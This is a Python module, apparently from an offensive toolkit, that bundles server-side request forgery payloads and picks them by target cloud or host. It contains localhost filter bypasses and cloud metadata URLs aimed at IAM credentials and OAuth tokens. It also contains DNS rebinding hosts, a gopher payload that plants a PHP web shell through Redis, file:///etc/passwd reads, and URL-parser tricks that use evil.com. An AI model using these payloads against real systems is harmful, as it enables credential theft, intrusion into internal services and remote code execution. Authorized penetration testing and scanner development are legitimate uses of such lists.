"""
SSRF Standard Payloads - Elite Arsenal

Author: V-8 Security Research Team
"""

from typing import List


LOCALHOST_BYPASS: List[str] = [
    # Basic
    "http://127.0.0.1", "http://localhost", "http://127.0.0.1:80",
    "http://127.0.0.1:443", "http://127.0.0.1:8080",
    
    # IPv6
    "http://[::1]", "http://[0:0:0:0:0:0:0:1]",
    "http://[::ffff:127.0.0.1]",
    
    # Decimal
    "http://2130706433",  # 127.0.0.1 in decimal
    "http://0x7f000001",  # 127.0.0.1 in hex
    "http://017700000001",  # 127.0.0.1 in octal
    
    # Zero
    "http://0.0.0.0", "http://0",
    
    # Short forms
    "http://127.1", "http://127.0.1",
    
    # Partial hex
    "http://0x7f.0x0.0x0.0x1",
    "http://0x7f.0.0.1",
    
    # Partial octal
    "http://0177.0.0.01",
    "http://0177.0.0.1",
    
    # Mixed
    "http://127.0x0.0x0.1",
    "http://0177.0.0.0x1",
]

CLOUD_METADATA: List[str] = [
    # AWS
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://169.254.169.254/latest/user-data/",
    "http://169.254.169.254/latest/dynamic/instance-identity/document",
    "http://169.254.169.254/latest/meta-data/hostname",
    "http://169.254.169.254/latest/meta-data/public-ipv4",
    "http://169.254.169.254/latest/meta-data/local-ipv4",
    
    # Google Cloud
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
    "http://169.254.169.254/computeMetadata/v1/",
    
    # Azure
    "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
    "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01",
    
    # DigitalOcean
    "http://169.254.169.254/metadata/v1/",
    "http://169.254.169.254/metadata/v1/hostname",
    
    # Alibaba
    "http://100.100.100.200/latest/meta-data/",
]

DNS_REBINDING: List[str] = [
    "http://127.0.0.1.nip.io",
    "http://127.0.0.1.xip.io",
    "http://127.0.0.1.sslip.io",
    "http://localtest.me",
    "http://spoofed.burpcollaborator.net",
]

PROTOCOL_SMUGGLING: List[str] = [
    # Gopher
    "gopher://127.0.0.1:25/_MAIL%20FROM%3A%3Cattacker%40evil.com%3E",
    "gopher://127.0.0.1:6379/_SET%20shell%20%22%3C%3Fphp%20system%28%24_GET%5B%27cmd%27%5D%29%3B%3F%3E%22",
    "gopher://127.0.0.1:11211/_%0d%0aset%20key%200%20100%2010%0d%0ahelloworld",
    
    # Dict
    "dict://127.0.0.1:11211/stat",
    "dict://127.0.0.1:6379/info",
    
    # File
    "file:///etc/passwd",
    "file:///C:/windows/win.ini",
    
    # LDAP
    "ldap://127.0.0.1:389/",
    
    # FTP
    "ftp://127.0.0.1:21/",
]

URL_BYPASS: List[str] = [
    # @ bypass
    "http://evil.com@127.0.0.1",
    "http://127.0.0.1#@evil.com",
    "http://127.0.0.1?@evil.com",
    "http://evil.com%40127.0.0.1",
    
    # Backslash trick
    "http://127.0.0.1\\@evil.com",
    
    # Encoded
    "http://%31%32%37%2e%30%2e%30%2e%31",
    "http://127%2e0%2e0%2e1",
    
    # Unicode
    "http://127。0。0。1",  # fullwidth dots
]


def get_all_payloads() -> List[str]:
    return LOCALHOST_BYPASS + CLOUD_METADATA + DNS_REBINDING + PROTOCOL_SMUGGLING + URL_BYPASS


def get_by_target(target: str) -> List[str]:
    target_map = {
        "aws": [p for p in CLOUD_METADATA if "169.254.169.254" in p and "google" not in p.lower()],
        "gcp": [p for p in CLOUD_METADATA if "google" in p.lower()],
        "azure": [p for p in CLOUD_METADATA if "api-version" in p],
        "localhost": LOCALHOST_BYPASS,
        "internal": LOCALHOST_BYPASS + DNS_REBINDING,
    }
    return target_map.get(target.lower(), get_all_payloads())


__all__ = ['LOCALHOST_BYPASS', 'CLOUD_METADATA', 'DNS_REBINDING', 'PROTOCOL_SMUGGLING', 'URL_BYPASS', 'get_all_payloads', 'get_by_target']
